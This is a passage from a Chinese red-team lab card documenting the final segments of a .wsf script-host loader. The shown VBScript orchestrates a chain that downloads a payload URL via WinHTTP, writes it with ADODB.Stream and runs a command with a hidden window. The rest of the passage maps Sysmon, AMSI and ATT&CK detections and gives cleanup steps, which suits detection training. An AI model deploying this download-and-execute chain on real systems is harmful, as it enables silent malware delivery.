检测/噪声：`sh.Run "<COMMAND>", 0, False` 触发 Sysmon 1（`ProcessCreate`：`ParentImage` 为宿主 `cscript.exe`/`wscript.exe`、`CommandLine` 含测试命令、窗口隐藏无 UI），并在 `wscript.exe`/`cscript.exe` 下伴随 AMSI 脚本扫描；`RunJsChain` 的写盘同样触发 Sysmon 11，不能因切换 `--engine jscript` 而认为规避了文件落盘审计。

### 10. 命令行解析、只读自检与 fatal 处理

本段实现 `GetNamed`、`ParseArgs`、`FatalAndQuit` 与 `RunSelftest`。`ParseArgs` 以选项白名单校验命令行并设置 `g_engine`/`g_mode`；`RunSelftest` 只做配置合并后的宿主机信息、JScript 跨引擎调用与 COM 可用性探测，不下载、不写 `<OUT_FILE>`、不调用 `sh.Run`；`FatalAndQuit` 按 D02 退出码 0–4 输出 `fatal` JSONL 并结束进程。

```vb
' 脚本宿主COM加载.wsf 第 10/11 段：命令行解析、只读自检与 fatal 处理
' GetNamed：大小写不敏感读取 WScript.Arguments.Named，缺失返回空串。
Function GetNamed(ByVal nm, ByVal name)
    Dim k
    GetNamed = ""
    For Each k In nm
        If LCase(CStr(k)) = LCase(name) Then
            GetNamed = nm(CStr(k))
            Exit Function
        End If
    Next
End Function

' ParseArgs：解析命名与位置参数、设置 g_engine/g_mode，返回选项字典；非法参数抛 E_ARG(1)。
Function ParseArgs()
    Dim d, nm, ua, k, engine, mode, lvl, scriptPos, hasSelfTest
    Set d = CreateObject("Scripting.Dictionary")
    Set nm = WScript.Arguments.Named
    Set ua = WScript.Arguments.Unnamed
    For Each k In nm
        If LCase(CStr(k)) = "help" Then
            d.Add "help", True
            Set ParseArgs = d
            Exit Function
        End If
    Next
    ' 白名单校验：未知选项直接拒绝，避免拼写错误被静默忽略
    For Each k In nm
        Select Case LCase(CStr(k))
            Case "config", "log-level", "log-file", "script", "payload-url", "out-file", _
                 "command", "engine", "mode", "selftest"
            Case Else
                RaiseCard 1, "E_ARG", "unknown option: --" & CStr(k)
        End Select
    Next
    d.Add "config", GetNamed(nm, "config")
    d.Add "log-level", GetNamed(nm, "log-level")
    d.Add "log-file", GetNamed(nm, "log-file")
    d.Add "script", GetNamed(nm, "script")
    d.Add "payload-url", GetNamed(nm, "payload-url")
    d.Add "out-file", GetNamed(nm, "out-file")
    d.Add "command", GetNamed(nm, "command")
    If ua.Count > 1 Then RaiseCard 1, "E_ARG", "too many positional arguments"
    scriptPos = ""
    If ua.Count = 1 Then scriptPos = ua(0)
    If Len(d.Item("script")) = 0 Then d.Item("script") = scriptPos
    engine = LCase(GetNamed(nm, "engine"))
    If Len(engine) = 0 Then engine = "vbscript"
    If engine <> "vbscript" And engine <> "jscript" Then RaiseCard 1, "E_ARG", "engine must be vbscript or jscript"
    mode = LCase(GetNamed(nm, "mode"))
    If Len(mode) = 0 Then mode = "chain"
    If mode <> "chain" And mode <> "local" Then RaiseCard 1, "E_ARG", "mode must be chain or local"
    lvl = GetNamed(nm, "log-level")
    If Len(lvl) > 0 And LevelOf(lvl) < 0 Then RaiseCard 1, "E_ARG", "log_level must be DEBUG/INFO/WARN/ERROR"
    hasSelfTest = False
    For Each k In nm
        If LCase(CStr(k)) = "selftest" Then hasSelfTest = True
    Next
    d.Add "engine", engine
    d.Add "mode", mode
    d.Add "selftest", hasSelfTest
    g_engine = engine
    g_mode = mode
    Set ParseArgs = d
End Function

' FatalAndQuit：按 g_err* 写 fatal JSONL 并以 D02 退出码结束；未分类错误归 E_INTERNAL(2)。
Sub FatalAndQuit(ByVal fallbackCode)
    Dim code, shortCode, detail
    code = g_errCode
    If code = 0 Then
        code = fallbackCode
        shortCode = "E_INTERNAL"
        detail = "unexpected runtime error"
    Else
        shortCode = g_errShort
        detail = g_errDetail
    End If
    EmitLog "ERROR", "fatal", code, "aborted", shortCode & ": " & detail, -1, "", -1
    WScript.Quit code
End Sub

' RunSelftest：只读核对宿主版本、跨引擎调用与 COM 可用性；不下载、不写 <OUT_FILE>、不启动子进程。
Sub RunSelftest()
    Dim probe
    EmitLog "DEBUG", "host.info", 0, HostInfo(), "", -1, "", -1
    ' 卡头基线为 WSH 5.8；低版本宿主缺少部分 COM/脚本行为保证，按 E_VERIFY(3) 拒绝
    If CDbl(WScript.Version) < 5.8 Then RaiseCard 3, "E_VERIFY", "WSH 5.8+ required"
    probe = ProbeComAvailability()
    EmitLog "INFO", "com.probe", 0, probe, "", -1, "", -1
    If InStr(1, probe, "ActiveXUnavailable", vbBinaryCompare) > 0 Then
        RaiseCard 3, "E_VERIFY", "JScript cross-engine probe failed: " & probe
    End If
    If InStr(1, probe, "COMUnavailable", vbBinaryCompare) > 0 Then RaiseCard 4, "E_PERM", probe
    EmitLog "INFO", "selftest.ok", 0, "selftest passed; no write, no run", "", -1, "", -1
    WScript.Echo "selftest ok: " & probe & ";remote=" & g_cfg.Item("remote_addr") & ";no_write=1;no_run=1"
End Sub
```

条件：见卡头前提；`--selftest` 只读核对配置、宿主版本与 COM 可用性，须在隔离靶场内运行；未知选项、非法枚举或越界取值按 `E_ARG`（退出码 1）拒绝。
检测/噪声：`--help` 只输出文本；`--selftest` 仅实例化 COM 对象并读配置，不写 `<OUT_FILE>`、不发起连接、不创建子进程；`fatal` 日志只含 `E_*` 短码与简短原因。

### 11. 主流程编排与 WSF 闭合

本段实现 `Main` 与顶层 `Main` 调用，并以 `]]></script></job></package>` 闭合 WSF 文件。`--mode chain` 用 WinHTTP 拉取 `<PAYLOAD_URL>` 的响应字节，`--mode local` 用确定性测试字节；随后按 `--engine` 分别执行 VBScript 二进制 `ADODB.Stream` 写盘 + `WScript.Shell.Run` 或 JScript 文本写盘 + `new ActiveXObject("WScript.Shell").Run`，任何受控错误统一由 `FatalAndQuit` 返回 D02 退出码 0–4。

```vb
' 脚本宿主COM加载.wsf 第 11/11 段：主流程编排与 WSF 闭合
' Main：程序入口；分派 --help / --selftest / 正式链，统一捕获受控错误并输出 fatal 与退出码。
Sub Main()
    Dim cli, body, status, remoteAddr, durationMs, written, rc, asciiText
    On Error Resume Next
    InitGlobals
    Set cli = ParseArgs()
    If Err.Number <> 0 Then FatalAndQuit 2
    On Error GoTo 0
    If cli.Exists("help") Then
        Usage
        WScript.Quit 0
    End If
    On Error Resume Next
    LoadConfig cli
    If Err.Number <> 0 Then FatalAndQuit 2
    On Error GoTo 0
    EmitLog "DEBUG", "host.info", 0, HostInfo(), "", -1, "", -1
    On Error Resume Next
    If cli.Item("selftest") Then
        RunSelftest
        If Err.Number <> 0 Then FatalAndQuit 2
        On Error GoTo 0
        WScript.Quit 0
    End If
    status = 0
    remoteAddr = g_cfg.Item("remote_addr")
    durationMs = 0
    If g_mode = "chain" Then
        HttpDownload g_cfg.Item("payload_url"), body, status, remoteAddr, durationMs
        If Err.Number <> 0 Then FatalAndQuit 2
        EmitLog "INFO", "http.get", 0, "WinHTTP GET ok: status=" & CStr(status), "", UBound(body) + 1, remoteAddr, durationMs
    Else
        LocalTestBytes body
        If Err.Number <> 0 Then FatalAndQuit 2
        EmitLog "INFO", "local.bytes", 0, "deterministic local test bytes prepared", "", UBound(body) + 1, "", -1
    End If
    If g_engine = "jscript" Then
        ' JScript 侧以 Type=2 文本模式写 ASCII 测试行，避免把 SAFEARRAY 跨引擎传递
        asciiText = "CSKF-LAB-JS-TEST"
        RunJsChain g_cfg.Item("out_file"), asciiText, g_cfg.Item("command"), written
        If Err.Number <> 0 Then FatalAndQuit 2
        EmitLog "INFO", "jscript.chain", 0, "JScript ActiveXObject/CreateObject chain finished", "", written, "", -1
    Else
        written = StreamWriteBinary(g_cfg.Item("out_file"), body)
        If Err.Number <> 0 Then FatalAndQuit 2
        EmitLog "INFO", "stream.save", 0, "ADODB.Stream binary save ok", "", written, "", -1
        rc = ShellRunCommand(g_cfg.Item("command"))
        If Err.Number <> 0 Then FatalAndQuit 2
        EmitLog "INFO", "shell.run", 0, "WScript.Shell.Run submitted (hidden, async); rc is not child exit code", "", -1, "", -1
    End If
    EmitLog "INFO", "chain.ok", 0, "lab chain finished", "", -1, "", -1
    If Err.Number <> 0 Then FatalAndQuit 2
    On Error GoTo 0
    WScript.Quit 0
End Sub

Main
    ]]></script>
  </job>
</package>
```

条件：见卡头前提；正式 `--mode chain` 需自建测试服务返回 200，否则按 `E_NET`/`E_TIMEOUT`（退出码 2）结束；`--mode local` 无需网络服务。
检测/噪声：每条错误以 `fatal` 单行 JSONL 记录 `E_*` 短码与简短原因；`--help` 只输出文本；`--selftest` 仅实例化 COM 对象不写 `<OUT_FILE>`、不发起连接、不创建子进程；正式链按第 7–9 段触发 Sysmon 1/3/11/22 与 AMSI 观测。

## 预期行为与失败分支

标准启动命令：`cscript.exe //nologo //B <SCRIPT_FILE>` 或 `wscript.exe //B <SCRIPT_FILE>`；`<SCRIPT_FILE>` 无扩展名或改名为 `.txt` 时用 `cscript.exe //nologo //B //E:vbscript <SCRIPT_FILE>` 或 `cscript.exe //nologo //B //E:jscript <SCRIPT_FILE>` 强制单语言引擎，本卡 `.wsf` 由 `<script language>` 决定引擎，不使用 `//E:`。`--selftest` 只输出 `selftest ok: ...;no_write=1;no_run=1`；`--mode chain --engine vbscript` 在回环测试服务返回 200 时按 `WinHTTP 下载 → ADODB.Stream(Type=1) 写盘 → WScript.Shell.Run(0, False)` 顺序完成；`--engine jscript` 由同 job 的 JScript 块用 `new ActiveXObject("WScript.Shell")` 与 `WScript.CreateObject("ADODB.Stream")` 写 ASCII 测试文本并提交隐藏命令；`--mode local` 用确定性 64 字节测试模式替代下载，便于无测试服务时核对落盘与进程链。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不读配置、不创建 COM、不写日志 | 0 | `E_OK` |
| `--selftest` | 四层合并与校验、探测 WSH 版本与 JScript 跨引擎调用、`ProbeComAvailability` 只读实例化 COM；`stdout` 输出 `selftest ok`，不下载、不写 `<OUT_FILE>`、不启动子进程 | 0 | `E_OK`（`config.loaded`/`com.probe`） |
| 正常 `--mode chain --engine vbscript` | `Open "GET", "<PAYLOAD_URL>", False → Send → ResponseBody` → `st.Type=1 → Open → Write → SaveToFile "<OUT_FILE>", 2 → Close` → `sh.Run "<COMMAND>", 0, False` | 0 | `E_OK`（`http.get`/`stream.save`/`shell.run`/`chain.ok`） |
| 正常 `--engine jscript` | JScript 侧 `WScript.CreateObject("ADODB.Stream")` 文本写盘与 `new ActiveXObject("WScript.Shell").Run(command,0,false)` 隐藏异步提交 | 0 | `E_OK`（`jscript.chain`/`chain.ok`） |
| `ADODB.Stream`/`WScript.Shell`/WinHTTP 创建或写盘失败 | 统一归权限/组件不可用；`0x800A01AD` 时附 `BitnessHint()` 提示改用 `SysWOW64\cscript.exe` | 4 | `E_PERM`（`fatal`） |
| 64 位宿主调用仅 32 位注册的 COM 组件 | `CreateObject`/`new ActiveXObject` 抛 `0x800A01AD`；改用 `"%SystemRoot%\SysWOW64\cscript.exe" //nologo //B <SCRIPT_FILE>` 重跑 | 4 | `E_PERM`（`fatal`，含 `SysWOW64\cscript.exe` 提示） |
| 自建测试服务未监听、连接被拒、超时（WinHTTP `0x80072EFD`/`0x80072EE2`）或响应体为空 | 不写 `<OUT_FILE>`、不启动子进程；`--mode local` 可脱离服务验证写盘链 | 2 | `E_NET` / `E_TIMEOUT`（`fatal`） |
| HTTP 状态非 200 或响应体超 1 MiB | 不写 `<OUT_FILE>`；避免把错误页或超大对象落盘 | 3 | `E_VERIFY` / `E_FRAME`（`fatal`） |
| 显式 `<CONFIG_FILE>` 不存在、未知参数、`--engine`/`--mode`/`--log-level` 非法、`<PAYLOAD_URL>` 含 userinfo/查询串或指向公网、`<OUT_FILE>` 含 `..` | 配置或参数校验阶段拒绝，不联网、不写盘 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB、字段类型非字符串、JScript 跨引擎探测失败 | 配置层拒绝；JScript 探测失败按校验失败处理 | 3 | `E_JSON` / `E_VERIFY`（`fatal`） |
| 组策略禁用 WSH 或禁用 ActiveX/COM | 宿主启动或 `CreateObject` 阶段失败，所有依赖 COM 的步骤不执行 | 4 | `E_PERM`（`fatal`） |

## 对应检测观测

以下观测点对应清单行的 Sysmon 1/11/3/22、AMSI 与 ATT&CK T1059.005/T1059.007；事件字段以目标 Windows 版本与 Sysmon 配置 manifest 为准，本卡只做文档核对，**未在实机采集事件**，规则名与阈值**写卡时回填**。字段与采集前提见 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 与 [Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)。

- **Sysmon 1（`ProcessCreate`）与安全日志 4688**：`cscript.exe`/`wscript.exe` 进程本身以 `Image`、`CommandLine`、`ParentImage`、`Hashes` 记录，命令行含 `//nologo`、`//B`、`<SCRIPT_FILE>` 与 `--engine`/`--mode` 等参数；`sh.Run "<COMMAND>", 0, False` 产生的子进程以 `ParentImage` 为 `cscript.exe`/`wscript.exe`、`ParentCommandLine` 含 `//B` 为关键关联字段。窗口样式 `0` 隐藏窗口但**不隐藏进程创建记录**；`wscript.exe //B` 与 `cscript.exe //nologo //B` 的命令行差异可用于区分宿主形态。`//E:vbscript`/`//E:jscript` 强制引擎场景会在命令行留下对应开关。若系统启用命令行审计（4688 的「在进程创建事件中包含命令行」），可交叉验证；未启用时只有 Sysmon 1 提供完整命令行。规则名与阈值**写卡时回填**。
- **Sysmon 11（`FileCreate`/`FileCreateStreamHash`，依配置）**：`ADODB.Stream.SaveToFile "<OUT_FILE>", 2` 创建或覆盖二进制文件时产生文件创建记录，可关联 `cscript.exe`/`wscript.exe` 的 `ProcessGuid`、`TargetFilename` 与 `Hashes`（若启用文件哈希）。VBScript 主链写的是 `Type=1` 原始字节（与 `ResponseBody` 一致），JScript 链写的是 `Type=2` ASCII 测试文本；两者落盘事件形态相同，**不能因引擎不同或隐藏窗口而误判无落盘**。`<LOG_FILE>` 的追加写也会产生文件写入审计，需按 `TargetFilename` 区分自产日志与 `<OUT_FILE>`。规则名与阈值**写卡时回填**。
- **AMSI 对 WSH 脚本的扫描**：Windows 10/11 的 AMSI 接口覆盖 `cscript.exe`/`wscript.exe` 执行的 VBScript/JScript（含 `.wsf` 内嵌脚本块），`Microsoft-Windows-AMSI` / `Amsi-Scan` ETW 与 EDR 的 AMSI 告警可记录脚本内容哈希、命中特征与扫描结果；`.wsf` 内 `<script language="VBScript">`/`<script language="JScript">` 以及 `CreateObject("WScript.Shell")`、`CreateObject("ADODB.Stream")`、`WinHttp.WinHttpRequest.5.1`、`ActiveXObject` 组合是典型静态线索。AMSI 只提供扫描与告警，不自动阻止；具体 ETW provider/event ID 与规则名随 Windows build 变化，**写卡时回填**。
- **Sysmon 3（`NetworkConnection`）与 Sysmon 22（`DNSQuery`）**：`WinHttpRequest` 同步 GET `<PAYLOAD_URL>` 建立到 `127.0.0.1:<端口>`（或隔离网段自建服务）的出站 TCP 连接，Sysmon 3 记录 `Image`、`ProcessGuid`、`DestinationIp`、`DestinationPort`、`Initiated:true`；若 URL 使用 `lab.test` 等测试域名，Sysmon 22 记录 `QueryName`、`QueryResults`。经 HTTP 代理或网关时代理访问日志可补充 URI 与 UA（`WinHttpRequest` 默认 UA 与浏览器不同，需与同主机脚本进程关联，单独 UA 不足定性）。`--mode local` 与 `--selftest` 无网络出站，可用作对照组。规则名与阈值**写卡时回填**。
- **COM/模块加载与误报面**：`WScript.Shell`、`ADODB.Stream`、`WinHttp.WinHttpRequest.5.1` 激活会伴随 `jscript.dll`/`vbscript.dll`、COM 相关 DLL 加载（Sysmon 7 `ImageLoad` 在启用模块加载采集时可见）与 DCOM/COM ETW；`0x800A01AD` 失败时无 `<OUT_FILE>` 与子进程，但可能有 COM 激活失败记录。误报面：管理员运维脚本、安装程序与备份任务同样使用 `cscript.exe`/`wscript.exe` 与 `ADODB.Stream`，应以「`//B` 隐藏批处理 + 下载/写盘/隐藏子进程三者同进程关联 + 非运维路径与节律」组合判断，不凭单个事件定性。
- **ATT&CK 回填**：**`T1059.005` Command and Scripting Interpreter: Visual Basic**（VBScript 与 `WScript`/`CScript` 解释器执行，<https://attack.mitre.org/techniques/T1059.005/>）与 **`T1059.007` Command and Scripting Interpreter: JavaScript**（JScript/`ActiveXObject` 执行，<https://attack.mitre.org/techniques/T1059.007/>）；下载与落盘阶段另与 `T1105`（Ingress Tool Transfer）上下文相关，但本卡只对清单行指定的 T1059.005/T1059.007 作 technique 回填。库内该卡专属检测规则映射条目与具体规则名**写卡时回填**。

## 清理与回滚

- 测试产物：删除 `<OUT_FILE>`（默认 `./out/lab_payload.bin`）、`<LOG_FILE>`（默认 `./cskf.jsonl`）、临时 `cskf.json` 与自建测试服务下载目录；确认仓库中只保留本卡 Markdown，无 `.bin`/`.jsonl`/`.json` 产物入库。
- 子进程与监听：`<COMMAND>` 默认 `cmd.exe /c exit /b 0` 会自行结束；若改用长驻测试命令，在隔离靶场按 `ParentImage` 与进程命令行只核对自己启动的子进程并结束，不做宽泛 `taskkill /IM`；停止本机自建测试服务（如 PowerShell 中自己启动的 `HttpListener` 进程）并用 `Get-NetTCPConnection -LocalPort 8443 -ErrorAction SilentlyContinue` 复验端口不再监听。
- 环境变量与策略：清除当前会话临时设置的 `CSKF_CONFIG`、`CSKF_SCRIPT_FILE`、`CSKF_PAYLOAD_URL`、`CSKF_OUT_FILE`、`CSKF_COMMAND`、`CSKF_LOG_FILE`、`CSKF_LOG_LEVEL`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_SCRIPT_FILE CSKF_PAYLOAD_URL CSKF_OUT_FILE CSKF_COMMAND CSKF_LOG_FILE CSKF_LOG_LEVEL`），复验 `Get-ChildItem Env:CSKF_*` 为空。若为测试临时调整过 WSH/ActiveX 组策略或 ETW/Sysmon 配置，按测试前备份恢复并核对；本卡不要求为运行而关闭防护。
- 复验方法：在隔离靶场重跑 `cscript.exe //nologo //B 脚本宿主COM加载.wsf --selftest` 期望输出 `selftest ok`、退出 0，确认 `no_write=1;no_run=1`；用 `Get-ChildItem` 核对 `<OUT_FILE>` 未被自检重新生成，`Get-ChildItem Env:CSKF_*` 无残留，临时测试服务与 8443 监听已关闭。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（卡头 7 字段、代码单元分段排布、注释与收尾四节）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与 `E_*` 短码、分段与注释细则）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-174 需求行与交付约定）。
- [控制通道与远程任务代码卡 README](../README.md)、[协议与帧格式约定](../协议与帧格式约定.md)（D03）、[server/API契约](../server/API契约.md)（D04）：本卡仅使用 D02 配置/日志/退出码口径，不套用 D03 帧或 D04 `/register`、`/poll`、`/result` 接口。
- [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)、[C2流量与协议特征/检测映射.md](../../C2流量与协议特征/检测映射.md)：Sysmon 1/3/11/22、4688、AMSI 与 ATT&CK 对照方向；具体规则名与阈值写卡时回填。

### 官方文档与标准

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| Microsoft：Windows Script Host `//B`、`//nologo`、`//E:` 与 WSF | <https://learn.microsoft.com/en-us/windows/win32/wsh/cscript> ；<https://learn.microsoft.com/en-us/windows/win32/wsh/wscript> ；<https://learn.microsoft.com/en-us/windows/win32/wsh/windows-script-files> | `cscript.exe`/`wscript.exe` 批处理与无 logo 参数、`//E:Engine` 强制引擎、`.wsf` `<job>`/`<script language>` 与多语言作业结构 |
| Microsoft：`WScript.Shell.Run` Method | <https://learn.microsoft.com/en-us/windows/win32/wsh/wshshell-run> | `intWindowStyle=0` 隐藏窗口、`bWaitOnReturn=False` 异步及返回值语义 |
| Microsoft：`ADODB.Stream` Object | <https://learn.microsoft.com/en-us/sql/ado/reference/ado-api/stream-object-ado> | `Type=1`(adTypeBinary)/`2`(adTypeText)、`Open`、`Write`、`SaveToFile` 与 `adSaveCreateOverWrite=2` |
| Microsoft：`WinHttpRequest` Object（`Open`、`Send`、`ResponseBody`、`SetTimeouts`） | <https://learn.microsoft.com/en-us/windows/win32/winhttp/winhttprequest-object> | 同步 `Open("GET", url, False)`、`ResponseBody` 字节数组、超时与 WinHTTP 错误码 |
| Microsoft：AMSI（Antimalware Scan Interface） | <https://learn.microsoft.com/en-us/windows/win32/amsi/antimalware-scan-interface-portal> | AMSI 对脚本宿主的内容扫描接口与防护定位 |
| MITRE ATT&CK：T1059.005、T1059.007 | <https://attack.mitre.org/techniques/T1059.005/> ；<https://attack.mitre.org/techniques/T1059.007/> | Visual Basic 与 JavaScript 脚本解释器技术编号与名称 |
| RFC 8259 | <https://www.rfc-editor.org/rfc/rfc8259> | JSON 语法；配置拒绝注释、尾随逗号、BOM 与 `NaN`/`Infinity` |

### 许可

本文与所附 `脚本宿主COM加载.wsf` 为项目原创内容，采用 MIT 许可（项目补写，编写日期 2026-12-23）。文中引用的 Microsoft 产品名称、COM 对象名、事件编号、错误码、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注；Windows Script Host、`ADODB.Stream` 与 `WinHttp.WinHttpRequest.5.1` 为 Windows 系统自带组件，使用与分发遵守其原许可。示例中的 `127.0.0.1`、`8443`、`/lab/payload.bin`、`cmd.exe /c exit /b 0`、`CSKF-LAB-JS-TEST` 及日志时间戳均为隔离靶场占位或虚构值，不含真实 C2 地址、令牌、凭据、密钥与真实恶意代码。

取得日期：2026-12-23。
